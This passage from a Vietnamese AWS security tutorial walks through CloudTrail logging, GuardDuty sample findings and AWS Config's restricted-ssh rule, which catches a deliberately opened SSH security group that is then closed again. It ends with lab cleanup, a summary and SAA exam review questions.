| `--enable-log-file-validation` | Mỗi giờ tạo một file digest có chữ ký, chứng minh log không bị sửa hay xoá | Bật | Luôn bật; kiểm bằng `aws cloudtrail validate-logs` |
| `--kms-key-id` | Mã hoá file log bằng KMS key của bạn thay vì SSE-S3 | Không dùng | Cần kiểm soát ai đọc được log (Bài 35) |
| `--cloud-watch-logs-log-group-arn` | Gửi thêm event vào CloudWatch Logs | Không dùng | Cần alarm gần thời gian thực, ví dụ khi có ai đăng nhập bằng root |
| Data event (`put-event-selectors`) | Ghi thêm thao tác trên dữ liệu: đọc, ghi object S3, gọi Lambda, đọc, ghi item DynamoDB | Không bật | Cần kiểm toán ai đọc file nào; tính tiền theo số event |
| `--is-organization-trail` | Một trail ghi cho mọi account trong Organization | Không | Nhiều account: tạo ở management account (Bài 50) |

Trail đầu tiên ghi management event không tính tiền phần CloudTrail; bạn chỉ trả tiền lưu S3. Trail thứ hai trở đi ghi lại cùng management event thì tính 2 USD mỗi 100.000 event. Data event tính 0,10 USD mỗi 100.000 event.

File log đầu tiên tới S3 sau khoảng hai phút. Sau đó tôi tạo một security group mở port 22 (để dùng cho mục 6) rồi tìm event đó trong S3:

```text
$ aws s3 ls s3://todo-trail-a1b2c3/AWSLogs/111122223333/CloudTrail/ap-southeast-1/2026/12/14/
2026-12-14 13:29:33       1117 111122223333_CloudTrail_ap-southeast-1_20261214T0630Z_pJqEzNctjL13FHAD.json.gz
2026-12-14 13:34:35      74705 111122223333_CloudTrail_ap-southeast-1_20261214T0635Z_80Gvd6cADVqFxe56.json.gz
$ aws s3 cp s3://todo-trail-a1b2c3/AWSLogs/111122223333/CloudTrail/ap-southeast-1/2026/12/14/111122223333_CloudTrail_ap-southeast-1_20261214T0635Z_80Gvd6cADVqFxe56.json.gz - | gzip -d \
    | jq '.Records[] | select(.eventName == "AuthorizeSecurityGroupIngress") | {eventTime, eventSource, eventName, awsRegion, sourceIPAddress, userAgent: .userAgent[0:40], user: .userIdentity.arn, requestParameters, readOnly, managementEvent}'
{
  "eventTime": "2026-12-14T06:33:51Z",
  "eventSource": "ec2.amazonaws.com",
  "eventName": "AuthorizeSecurityGroupIngress",
  "awsRegion": "ap-southeast-1",
  "sourceIPAddress": "14.191.x.x",
  "userAgent": "aws-cli/2.43.3 md/awscrt#0.38.1 ua/2.1 o",
  "user": "arn:aws:sts::111122223333:assumed-role/AWSReservedSSO_ClaudeLab_EXAMPLE/<user>",
  "requestParameters": {
    "groupId": "sg-05631324868800a05",
    "ipPermissions": {
      "items": [
        {
          "ipProtocol": "tcp",
          "fromPort": 22,
          "toPort": 22,
          "groups": {},
          "ipRanges": {
            "items": [
              {
                "cidrIp": "0.0.0.0/0"
              }
            ]
          },
          "ipv6Ranges": {},
          "prefixListIds": {}
        }
      ]
    }
  },
  "readOnly": false,
  "managementEvent": true
}
```

Mỗi file là một mảng `Records` nén gzip, đặt theo đường dẫn `AWSLogs/<account>/CloudTrail/<region>/<năm>/<tháng>/<ngày>/`. `readOnly: false` cho biết đây là thao tác thay đổi, `managementEvent: true` là management event. Với lượng log lớn, bạn không đọc từng file như vậy mà tạo bảng Athena trỏ vào bucket, hoặc dùng **CloudTrail Lake** (kho event có sẵn SQL, tính tiền theo GB nạp vào và GB quét).

CloudTrail ghi lại việc gọi API, không ghi nội dung request HTTP tới app của bạn (đó là việc của log WAF, log ALB, log CloudFront) và không ghi lưu lượng mạng (đó là VPC Flow Logs, Bài 11).

#### 5. GuardDuty: phát hiện mối đe doạ

GuardDuty đọc liên tục ba nguồn dữ liệu nền: management event của CloudTrail, VPC Flow Logs và DNS log của VPC. Bạn không phải bật Flow Logs hay tạo trail: GuardDuty lấy thẳng một bản sao độc lập từ AWS. Từ đó nó tìm các dấu hiệu như máy EC2 gọi tới máy chủ điều khiển của botnet hay pool đào coin, credentials của instance role bị dùng từ ngoài AWS, có người dò port hay đoán mật khẩu SSH, ai đó tắt Block Public Access của bucket, gọi API từ IP Tor... Ngoài ra còn các protection plan cho S3, EKS, RDS, Lambda, quét malware trên EBS.

Bật GuardDuty là tạo một **detector** cho region:

```text
$ aws guardduty create-detector --enable --finding-publishing-frequency FIFTEEN_MINUTES --tags Project=aws-lab
{ "DetectorId": "af94eb7be3404d63a6a63dd5085b2ab6" }
$ aws guardduty get-detector --detector-id $DET --query "{Status:Status,Features:Features[].[Name,Status]}" --output json
{
    "Status": "ENABLED",
    "Features": [
        [
            "CLOUD_TRAIL",
            "ENABLED"
        ],
        [
            "DNS_LOGS",
            "ENABLED"
        ],
        [
            "FLOW_LOGS",
            "ENABLED"
        ],
        [
            "S3_DATA_EVENTS",
            "ENABLED"
        ],
        [
            "EKS_AUDIT_LOGS",
            "ENABLED"
        ],
        [
            "EBS_MALWARE_PROTECTION",
            "ENABLED"
        ],
        [
            "RDS_LOGIN_EVENTS",
            "ENABLED"
        ],
        [
            "AI_PROTECTION",
            "DISABLED"
        ],
        [
            "EKS_RUNTIME_MONITORING",
            "DISABLED"
        ],
        [
            "LAMBDA_NETWORK_LOGS",
            "ENABLED"
        ],
        [
            "RUNTIME_MONITORING",
            "DISABLED"
        ]
    ]
}
```

Phần lớn protection plan được bật luôn. Mọi thứ miễn phí 30 ngày đầu cho mỗi account và region; sau đó tính theo lượng event và GB log phân tích. Một account vừa bật chưa có finding nào. Để xem finding trông ra sao mà không phải tấn công thật, GuardDuty có API tạo **sample finding**:

```text
$ aws guardduty create-sample-findings --detector-id $DET \
    --finding-types "UnauthorizedAccess:EC2/SSHBruteForce" "Recon:EC2/PortProbeUnprotectedPort" \
      "CryptoCurrency:EC2/BitcoinTool.B!DNS" "UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS" \
      "Policy:S3/BucketBlockPublicAccessDisabled"
(không in gì: thành công)
$ aws guardduty get-findings --detector-id $DET --finding-ids $(aws guardduty list-findings --detector-id $DET --query FindingIds --output text) \
    --query "sort_by(Findings,&Severity)[].[Severity, Type, Title]" --output text
2.0	Policy:S3/BucketBlockPublicAccessDisabled	Amazon S3 Block Public Access was disabled for the S3 bucket GeneratedFindingS3Bucket.
2.0	Recon:EC2/PortProbeUnprotectedPort	An unprotected port on EC2 instance i-99999999 is being probed.
2.0	UnauthorizedAccess:EC2/SSHBruteForce	198.51.100.0 is performing SSH brute force attacks against i-99999999.
8.0	CryptoCurrency:EC2/BitcoinTool.B!DNS	The EC2 instance i-99999999 queried a Bitcoin-related domain name.
8.0	UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS	Credentials for instance role GeneratedFindingUserName were used from an external IP address.
```

Mức nghiêm trọng là một số: thấp (1,0 tới 3,9), trung bình (4,0 tới 6,9), cao (7,0 tới 8,9); mức critical (từ 9,0) dành cho chuỗi tấn công nhiều bước mà Extended Threat Detection ghép lại. Máy hỏi tên miền liên quan tới Bitcoin và credentials bị dùng từ ngoài AWS là mức cao: rất có thể máy đã bị chiếm. Sample finding mang tài nguyên giả (`i-99999999`, `GeneratedFindingS3Bucket`), và trên console có nhãn `[SAMPLE]`:

![Sample finding của GuardDuty](/assets/images/post_260/console-03-guardduty.jpg)

GuardDuty chỉ phát hiện, không tự xử lý. Cách làm thường gặp: finding được gửi vào **EventBridge** (Bài 45), một rule bắt finding có severity cao và gọi Lambda để cô lập máy (đổi sang security group không cho traffic nào), thu hồi credentials, hoặc gửi cảnh báo qua SNS. Đề thi: "phát hiện máy EC2 đang đào coin hay giao tiếp với IP độc hại, không cần cài agent" là GuardDuty.

#### 6. AWS Config: cấu hình có đúng quy định không

##### 6.1. Recorder và rule

AWS Config có hai việc. Thứ nhất, nó **ghi lại cấu hình** của tài nguyên mỗi khi tài nguyên thay đổi, thành các configuration item, để bạn xem lịch sử: security group này trông thế nào lúc 9 giờ hôm qua. Thứ hai, **Config rule** đánh giá cấu hình theo quy tắc và đánh dấu tài nguyên COMPLIANT hoặc NON_COMPLIANT. AWS có hàng trăm managed rule (`restricted-ssh`, `s3-bucket-public-read-prohibited`, `encrypted-volumes`, `rds-multi-az-support`...); bạn cũng viết được rule riêng bằng Lambda hoặc Guard.

Config tính tiền theo configuration item ghi được và số lần đánh giá rule, nên lab chỉ ghi một loại tài nguyên là security group. Config dùng service-linked role để đọc cấu hình, và ghi lịch sử vào bucket (dùng chung bucket của trail, thêm hai statement cho `config.amazonaws.com`):

```text
$ aws iam create-service-linked-role --aws-service-name config.amazonaws.com --query Role.Arn --output text
arn:aws:iam::111122223333:role/aws-service-role/config.amazonaws.com/AWSServiceRoleForConfig
$ aws configservice put-configuration-recorder \
    --configuration-recorder name=default,roleARN=arn:aws:iam::111122223333:role/aws-service-role/config.amazonaws.com/AWSServiceRoleForConfig \
    --recording-group '{"allSupported":false,"includeGlobalResourceTypes":false,"resourceTypes":["AWS::EC2::SecurityGroup"],"recordingStrategy":{"useOnly":"INCLUSION_BY_RESOURCE_TYPES"}}'
(không in gì: thành công)
$ aws configservice put-delivery-channel --delivery-channel name=default,s3BucketName=todo-trail-a1b2c3
(không in gì: thành công)
$ aws configservice start-configuration-recorder --configuration-recorder-name default
(không in gì: thành công)
$ aws configservice put-config-rule --config-rule '{"ConfigRuleName":"restricted-ssh","Source":{"Owner":"AWS","SourceIdentifier":"INCOMING_SSH_DISABLED"},"Scope":{"ComplianceResourceTypes":["AWS::EC2::SecurityGroup"]}}'
(không in gì: thành công)
```

Rule `restricted-ssh` (managed rule `INCOMING_SSH_DISABLED`) đánh dấu NON_COMPLIANT mọi security group cho phép port 22 từ `0.0.0.0/0`. Nó được đánh giá mỗi khi một security group thay đổi.

##### 6.2. Bắt một security group mở SSH

Tạo một security group mở SSH ra Internet, đúng điều rule cấm:

```text
$ aws ec2 create-security-group --group-name todo-bad-ssh --description "Bai 37: SSH mo ra Internet" --vpc-id $VPC \
    --tag-specifications "ResourceType=security-group,Tags=[{Key=Project,Value=aws-lab}]" --query GroupId --output text
sg-05631324868800a05
$ aws ec2 authorize-security-group-ingress --group-id $SG --protocol tcp --port 22 --cidr 0.0.0.0/0 --query "SecurityGroupRules[0].SecurityGroupRuleId" --output text
sgr-0dea98918f58a345f
(lúc 13:33:51)
```

Khoảng nửa phút sau:

```text
$ aws configservice get-compliance-details-by-config-rule --config-rule-name restricted-ssh \
    --query "EvaluationResults[].[EvaluationResultIdentifier.EvaluationResultQualifier.ResourceId,ComplianceType,ResultRecordedTime]" --output text
sg-03860f3044268cf1d	COMPLIANT	2026-12-14T13:34:10.439000+07:00
sg-08e0196880b5479cd	COMPLIANT	2026-12-14T13:34:13.918000+07:00
sg-08ed5037d2d5a2914	COMPLIANT	2026-12-14T13:34:12.949000+07:00
sg-0f9096eb8668e05bd	COMPLIANT	2026-12-14T13:34:13.163000+07:00
sg-05631324868800a05	NON_COMPLIANT	2026-12-14T13:34:06.824000+07:00
sg-e8269b92	NON_COMPLIANT	2026-12-14T13:34:06.116000+07:00
$ aws ec2 describe-security-groups --group-ids sg-e8269b92 --query "SecurityGroups[0].{Name:GroupName,Desc:Description,Inbound:IpPermissions[].[IpProtocol,IpRanges[0].CidrIp]}" --output json
{
    "Name": "default",
    "Desc": "default VPC security group",
    "Inbound": [
        [
            "-1",
            "0.0.0.0/0"
        ]
    ]
}
```

`sg-05631324868800a05` vừa tạo bị đánh dấu NON_COMPLIANT như dự kiến. Bất ngờ là `sg-e8269b92` cũng NON_COMPLIANT: đó là security group `default` của **default VPC** trong account, có từ lâu, cho phép **mọi** traffic từ `0.0.0.0/0`. Nó không gắn vào network interface nào nên hiện chưa gây hại, nhưng chỉ cần một máy được tạo vội trong default VPC với security group mặc định là máy đó mở toang. Đây đúng là loại vấn đề Config sinh ra để tìm: không ai nhớ nó tồn tại cho tới khi có công cụ quét. Bản lab không sửa security group này vì nó không do lab tạo; với account thật, bạn nên xoá rule inbound của nó, hoặc xoá luôn default VPC nếu không dùng.

Sửa security group của lab bằng cách gỡ rule:

```text
$ aws ec2 revoke-security-group-ingress --group-id $SG --protocol tcp --port 22 --cidr 0.0.0.0/0 --query Return
true
(lúc 13:35:39)
```

```text
$ aws configservice get-compliance-details-by-config-rule --config-rule-name restricted-ssh \
    --query "EvaluationResults[?EvaluationResultIdentifier.EvaluationResultQualifier.ResourceId=='$SG'].[ComplianceType,ResultRecordedTime]" --output text
COMPLIANT	2026-12-14T13:36:11.857000+07:00
$ aws configservice get-resource-config-history --resource-type AWS::EC2::SecurityGroup --resource-id $SG \
    --query "configurationItems[].[configurationItemCaptureTime, configurationItemStatus, configuration]" --output json \
  | jq -c '.[] | [.[0], .[1], (.[2] | fromjson | [.ipPermissions[] | "\(.ipProtocol) \(.fromPort)-\(.toPort) \(.ipRanges // [] | join(","))"])]'
["2026-12-14T13:35:58.063000+07:00","OK",[]]
["2026-12-14T13:33:52.534000+07:00","ResourceDiscovered",["tcp 22-22 0.0.0.0/0"]]
```

Rule đánh giá lại và chuyển sang COMPLIANT khoảng 30 giây sau khi gỡ. Lịch sử cấu hình có hai configuration item: lúc tạo (`ResourceDiscovered`, có rule port 22) và sau khi sửa (không còn rule nào). Kết hợp với CloudTrail (ai gọi `AuthorizeSecurityGroupIngress`), bạn trả lời được đủ câu hỏi: cấu hình sai là gì, có từ lúc nào, ai làm, và đã sửa chưa.

Config rule cũng tự sửa được: gắn **remediation action** (một SSM Automation document, ví dụ `AWS-DisablePublicAccessForSecurityGroup`) để tự gỡ rule vi phạm. Nhiều rule đóng gói theo một chuẩn (CIS, PCI DSS...) gọi là **conformance pack**. Đề thi: "theo dõi cấu hình thay đổi theo thời gian, kiểm tra tài nguyên có tuân thủ quy định" là Config; "ai đã thay đổi" là CloudTrail.

#### 7. Các dịch vụ còn lại

**Amazon Inspector** quét lỗ hổng phần mềm: gói hệ điều hành và thư viện có CVE trên máy EC2, trong container image ở ECR, trong code và thư viện của hàm Lambda; với EC2 còn kiểm tra port nào đang mở ra mạng. Inspector quét EC2 qua SSM agent (máy phải được Systems Manager quản lý, nghĩa là role của máy có policy `AmazonSSMManagedInstanceCore`) hoặc không cần agent bằng cách chụp snapshot EBS để quét. Máy todo app không có policy đó nên lab bài này không dùng Inspector; Bài 38 bật quét image ECR. Account mới có 15 ngày dùng thử. Đề thi: "quét EC2 và image tìm lỗ hổng đã biết (CVE)" là Inspector.

**Amazon Macie** dùng machine learning và mẫu nhận dạng để tìm dữ liệu nhạy cảm trong S3: số thẻ tín dụng, số hộ chiếu, thông tin cá nhân (PII), khoá bí mật. Nó cũng đánh giá bucket nào public, không mã hoá. 30 ngày dùng thử cho automated discovery; sau đó tính theo số bucket và GB dữ liệu quét. Đề thi: "tìm PII trong S3" là Macie, không phải GuardDuty hay Inspector.

**AWS Security Hub** gom finding của GuardDuty, Inspector, Macie, Config, IAM Access Analyzer, Firewall Manager và sản phẩm của bên thứ ba về một chỗ theo định dạng chung, chấm điểm account theo các chuẩn (AWS Foundational Security Best Practices, CIS, PCI DSS), và gom được nhiều account, nhiều region. Hiện nay phần kiểm tra cấu hình theo chuẩn mang tên riêng là **Security Hub CSPM**, còn **Security Hub** bản mới đứng trên nó, liên kết các finding thành rủi ro và có các gói giá riêng. Lab không bật Security Hub: phần chấm điểm theo chuẩn cần AWS Config ghi cấu hình của mọi loại tài nguyên được kiểm tra, và với một account lab gần như trống thì nó không cho thấy gì nhiều hơn mục 5 và mục 6. Đề thi: "một chỗ xem tình trạng bảo mật của nhiều account, tổng hợp finding" là Security Hub.

**Amazon Detective** dùng khi đã có một finding và cần điều tra: nó dựng đồ thị từ CloudTrail, VPC Flow Logs, finding của GuardDuty để trả lời "IP này đã gọi những gì, role này đã làm gì trong mấy ngày trước đó". Đề thi: "điều tra nguyên nhân gốc của một finding" là Detective.

**AWS Firewall Manager** áp chính sách bảo mật thống nhất cho mọi account trong AWS Organizations: web ACL của WAF, Shield Advanced, security group, Network Firewall, Route 53 Resolver DNS Firewall. Tài nguyên mới tạo ở account nào cũng tự được gắn chính sách. Cần Organizations và AWS Config. Đề thi: "áp WAF rule cho mọi ALB của mọi account trong Organization" là Firewall Manager.

**AWS Network Firewall** là firewall có trạng thái đặt trong VPC, lọc traffic ra vào VPC theo IP, port, tên miền, mẫu Suricata. Khác WAF ở chỗ nó làm việc ở mức mạng cho mọi giao thức, không chỉ HTTP trước CloudFront hay ALB. Đề thi: "lọc traffic ra Internet của VPC theo tên miền" là Network Firewall.

Các dịch vụ này bổ sung cho nhau. Một chuỗi điển hình: GuardDuty phát hiện máy gọi tới pool đào coin; finding hiện trong Security Hub; EventBridge gọi Lambda cô lập máy; người trực dùng Detective xem máy bị chiếm từ đâu; CloudTrail cho biết ai đã mở security group cho phép điều đó; Config rule được thêm để lần sau phát hiện ngay cấu hình sai; Inspector báo gói phần mềm có lỗ hổng trên máy cần vá.

#### 8. Kiểm tra

**Mức 1: chạy script.** `check-37.sh` kiểm tra web ACL, việc gắn vào CloudFront, log, các request chặn và cho qua, và việc tắt GuardDuty, Config sau lab:

```text
$ DOMAIN=example.com bash check-37.sh
PASS  1. web ACL có 5 rule đúng thứ tự: ip-reputation,api-rate-limit,common,known-bad-inputs,sqli
PASS  2. distribution của todo.example.com gắn đúng web ACL
PASS  3. log WAF ghi vào log group aws-waf-logs-todo
PASS  4. request bình thường qua được: 200
PASS  5. XSS trong query bị chặn: 403
PASS  6. SQL injection trong query bị chặn: 403
PASS  7. body 10 KB tới được app (SizeRestrictions_BODY chỉ Count): 401
PASS  8. GuardDuty và Config recorder đã tắt sau lab
Kết quả: 8 PASS, 0 FAIL
```

**Mức 2: tự kiểm bằng tay.**

- Mở tab **Sampled requests** của rule `common` trên console WAF, tìm một request bị chặn và đối chiếu với bản ghi trong log group `aws-waf-logs-todo`.
- Đổi `rate_limit` xuống 20, apply, chạy `rate.sh` và xem bao lâu thì bắt đầu bị chặn.
- Trong CloudTrail event history, lọc theo `Event source = wafv2.amazonaws.com` để thấy các lời gọi `CreateWebACL`, `UpdateWebACL` do Terraform gửi.
- Tạo lại security group mở port 22 khi Config đang chạy, rồi tìm event `AuthorizeSecurityGroupIngress` của nó trong event history.

**Mức 3: tự làm thêm.**

- Thêm rule geo match chỉ cho phép request từ Việt Nam tới `/api/*`; thử bằng một VPN.
- Thêm rule đọc header `x-api-key` bằng `byte_match_statement` và chặn `/api/admin` khi không có header đó.
- Tạo rule EventBridge bắt finding GuardDuty có severity từ 7 và gửi email qua SNS; tạo lại sample finding để thử.
- Gắn remediation action `AWS-DisablePublicAccessForSecurityGroup` vào rule `restricted-ssh` và xem Config tự gỡ rule vi phạm.

#### 9. Dọn tài nguyên

GuardDuty, Config và security group thử đã được xoá ngay sau khi xem kết quả, để không tính tiền theo thời gian:

```text
$ aws guardduty delete-detector --detector-id $DET
(không in gì: thành công)
$ aws configservice stop-configuration-recorder --configuration-recorder-name default
(không in gì: thành công)
$ aws configservice delete-config-rule --config-rule-name restricted-ssh
(không in gì: thành công)
$ aws configservice delete-delivery-channel --delivery-channel-name default
(không in gì: thành công)
$ aws configservice delete-configuration-recorder --configuration-recorder-name default
(không in gì: thành công)
$ aws iam delete-service-linked-role --role-name AWSServiceRoleForConfig
{
    "DeletionTaskId": "task/aws-service-role/config.amazonaws.com/AWSServiceRoleForConfig/826027c9-e1c6-452b-82f6-cfb616f0184c"
}
$ aws ec2 delete-security-group --group-id $SG
{
    "Return": true,
    "GroupId": "sg-05631324868800a05"
}
$ aws cloudtrail delete-trail --name todo-trail

aws: [ERROR]: An error occurred (AccessDeniedException) when calling the DeleteTrail operation: User: arn:aws:sts::111122223333:assumed-role/AWSReservedSSO_ClaudeLab_EXAMPLE/<user> is not authorized to perform: cloudtrail:DeleteTrail on resource: arn:aws:cloudtrail:ap-southeast-1:111122223333:trail/todo-trail with an explicit deny in an identity-based policy
```

Lệnh xoá trail bị từ chối. Role mà tôi dùng trong lab có một policy **chặn rõ ràng** (explicit deny) việc xoá và tắt CloudTrail. Đây là cách làm đúng trong account thật: kẻ tấn công lấy được quyền admin thường xoá log trước tiên để xoá dấu vết, nên chặn việc đó ngay bằng IAM policy (hoặc bằng SCP của Organizations, Bài 50) là một lớp bảo vệ quan trọng. Chặn ở đây là **deny**: deny luôn thắng allow, nên dù role có `AdministratorAccess` cũng không xoá được. Trail ghi management event lần đầu không tính tiền nên tôi giữ nó lại, và giữ bucket nhận log.

Còn lại là web ACL và hạ tầng của todo app. Bài 38 làm việc với Docker image và ECR, Bài 39 dựng lại todo API trên ECS, nên tôi xoá hết hạ tầng của Bài 36 và 37, theo thứ tự ngược với lúc tạo. `infra/web` xoá trước: web ACL đang gắn vào một distribution thì không xoá được, và xoá distribution cũng là gỡ web ACL.

```bash
terraform -chdir=infra/web destroy     # CloudFront, bucket frontend, bản ghi DNS
terraform -chdir=infra/waf destroy     # web ACL, log group
terraform -chdir=infra/asg destroy     # ALB, Auto Scaling group
terraform -chdir=infra/auth destroy    # Cognito user pool
terraform -chdir=infra/config destroy
terraform -chdir=infra/dynamodb destroy
```

```text
web: Resources: 0 added, 0 changed, 23 destroyed.
waf: Resources: 0 added, 0 changed, 3 destroyed.
asg: Resources: 0 added, 0 changed, 24 destroyed.
auth: Resources: 0 added, 0 changed, 9 destroyed.
config: Resources: 0 added, 0 changed, 3 destroyed.
dynamodb: Resources: 0 added, 0 changed, 1 destroyed.
```

Interface endpoint của Systems Manager (khai báo ở Bài 9, bật lại cho Bài 36) cũng tắt bằng `enable_ssm_endpoints = false` trong `infra/network` (`0 added, 0 changed, 5 destroyed`). Nếu bạn muốn giữ todo app mà chỉ bỏ WAF, đặt `web_acl_arn = ""` trong `infra/web/terraform.tfvars`, apply `infra/web` trước (gỡ web ACL khỏi distribution) rồi mới destroy `infra/waf`.

#### Tóm tắt

- AWS WAF lọc request HTTP ở lớp 7, trước CloudFront, ALB, API Gateway, Cognito. Web ACL là danh sách rule xét theo priority; managed rule group của AWS chặn sẵn XSS, SQLi, Log4j, IP xấu. Web ACL cho CloudFront tạo ở `us-east-1`.
- Rate-based rule đếm request theo IP trong một cửa sổ thời gian; có độ trễ nên không dùng để đếm hạn mức chính xác.
- Rule chặn nhầm thì đổi action của đúng rule đó sang Count bằng `rule_action_override`, không bỏ cả rule group. Log WAF cho biết rule nào khớp.
- Shield Standard tự bật, miễn phí, chống DDoS lớp 3, 4. Shield Advanced thêm đội SRT, cost protection, bảo vệ lớp 7 cùng WAF.
- CloudTrail ghi mọi lời gọi API. Event history giữ 90 ngày management event, miễn phí. Trail ghi vào S3 lâu dài, nên bật multi-region và log file validation, và chặn việc xoá trail bằng deny.
- GuardDuty phát hiện mối đe doạ từ CloudTrail, VPC Flow Logs, DNS log mà không cần bật các nguồn này; finding gửi vào EventBridge để tự xử lý.
- AWS Config ghi lịch sử cấu hình và đánh giá rule; kết hợp với CloudTrail cho biết cấu hình sai là gì và ai gây ra.
- Inspector quét lỗ hổng phần mềm, Macie tìm dữ liệu nhạy cảm trong S3, Security Hub tổng hợp finding, Detective điều tra, Firewall Manager áp chính sách cho nhiều account.

#### Góc ôn thi SAA

| Đề nói | Nghĩ ngay tới |
|---|---|
| Chặn SQL injection, XSS vào ứng dụng web sau CloudFront hoặc ALB | AWS WAF với managed rule group |
| Giới hạn số request từ một IP, chặn bot gửi dồn dập | WAF rate-based rule |
| Chỉ cho người dùng ở vài quốc gia truy cập | WAF geo match (hoặc geo restriction của CloudFront nếu chặn cả site) |
| Chặn IP cụ thể khi app ở sau ALB | WAF IP set trên ALB (NACL không thấy IP thật nếu có CloudFront phía trước) |
| Bảo vệ khỏi DDoS, có đội hỗ trợ 24/7, hoàn chi phí scale khi bị tấn công | Shield Advanced |
| DDoS lớp 3, 4 thông thường, không tốn thêm tiền | Shield Standard (đã tự bật) |
| Áp WAF rule cho mọi account trong Organization | Firewall Manager |
| Ai đã xoá bucket, ai đã đổi security group | CloudTrail |
| Lưu log API lâu hơn 90 ngày, cho mọi region | Trail multi-region ghi vào S3 |
| Chứng minh log CloudTrail không bị sửa | Log file validation |
| Ghi lại việc đọc object S3 hay gọi Lambda | CloudTrail data event |
| EC2 giao tiếp với IP độc hại, đào coin, credentials bị dùng bất thường | GuardDuty |
| Tài nguyên có tuân thủ quy định không, cấu hình đã thay đổi ra sao theo thời gian | AWS Config (rule, configuration history) |
| Tự sửa cấu hình vi phạm | Config rule với remediation (SSM Automation) |
| Quét CVE trên EC2, image ECR, Lambda | Amazon Inspector |
| Tìm PII, số thẻ tín dụng trong S3 | Amazon Macie |
| Một bảng tổng hợp finding bảo mật của nhiều account | AWS Security Hub |
| Điều tra nguyên nhân gốc của một finding | Amazon Detective |

#### Câu hỏi ôn tập

**1.** Web ACL có rule `AWSManagedRulesCommonRuleSet` chặn các request upload ảnh dạng base64 hợp lệ vì body quá lớn. Cách sửa ít ảnh hưởng nhất là gì?

<details markdown="1">
<summary>Đáp án</summary>

Thêm `rule_action_override` cho đúng rule `SizeRestrictions_BODY` với action Count. Các rule còn lại trong group vẫn chặn như cũ. Không đổi `override_action` của cả group sang Count, vì như vậy XSS, LFI, SSRF cũng chỉ còn được đếm. Có thể thêm điều kiện để chỉ bỏ qua giới hạn ở đường dẫn upload, bằng cách dùng label của rule `SizeRestrictions_BODY` trong một rule tự viết.

</details>

**2.** Một công ty muốn ghi lại mọi lời gọi API trong tất cả region của 20 account, lưu 7 năm, và chứng minh được log không bị sửa. Cần cấu hình gì?

<details markdown="1">
<summary>Đáp án</summary>

Tạo một **organization trail** multi-region ở management account, ghi vào một bucket S3 ở account log riêng, bật **log file validation**. Bucket dùng S3 Object Lock (Bài 25) và lifecycle chuyển sang Glacier để lưu 7 năm rẻ. Chặn việc tắt hay xoá trail bằng SCP. Event history 90 ngày không đủ.

</details>

**3.** Nhóm bảo mật cần biết khi nào một máy EC2 gửi traffic tới một địa chỉ IP được biết là máy chủ điều khiển của botnet, và không muốn cài agent lên máy. Dùng dịch vụ nào?

<details markdown="1">
<summary>Đáp án</summary>

Amazon GuardDuty. Nó phân tích VPC Flow Logs và DNS log (cùng CloudTrail) mà không cần agent, và có finding loại `Backdoor:EC2/C&CActivity`. Inspector quét lỗ hổng phần mềm, không theo dõi traffic; Config kiểm tra cấu hình, không phát hiện hành vi.

</details>

**4.** Sau một sự cố, công ty muốn mọi security group mở port 22 ra `0.0.0.0/0` bị phát hiện và tự đóng lại trong vài phút. Thiết kế thế nào?

<details markdown="1">
<summary>Đáp án</summary>

AWS Config với managed rule `restricted-ssh` (`INCOMING_SSH_DISABLED`), gắn **automatic remediation** bằng SSM Automation document gỡ rule inbound vi phạm. Config đánh giá mỗi khi security group thay đổi, nên vi phạm được sửa gần như ngay. Với nhiều account, triển khai bằng conformance pack hoặc Firewall Manager security group policy.

</details>

**5.** Một ứng dụng sau ALB bị tấn công DDoS lớp 7: hàng triệu request HTTP hợp lệ từ hàng nghìn IP. Shield Standard không ngăn được. Các lựa chọn là gì?

<details markdown="1">
<summary>Đáp án</summary>

Shield Standard chỉ chống DDoS lớp 3 và 4. Cho lớp 7: gắn AWS WAF vào ALB (hoặc đặt CloudFront phía trước rồi gắn WAF vào CloudFront) với rate-based rule, Bot Control, IP reputation; hoặc đăng ký Shield Advanced để có tự động giảm thiểu lớp 7, đội SRT hỗ trợ và cost protection cho chi phí scale do tấn công.

</details>

Bài tiếp theo chuyển sang container: đóng gói todo API thành Docker image, đẩy lên Amazon ECR, quét lỗ hổng bằng Inspector và dọn image cũ bằng lifecycle policy, chuẩn bị cho việc chạy trên ECS ở Bài 39.
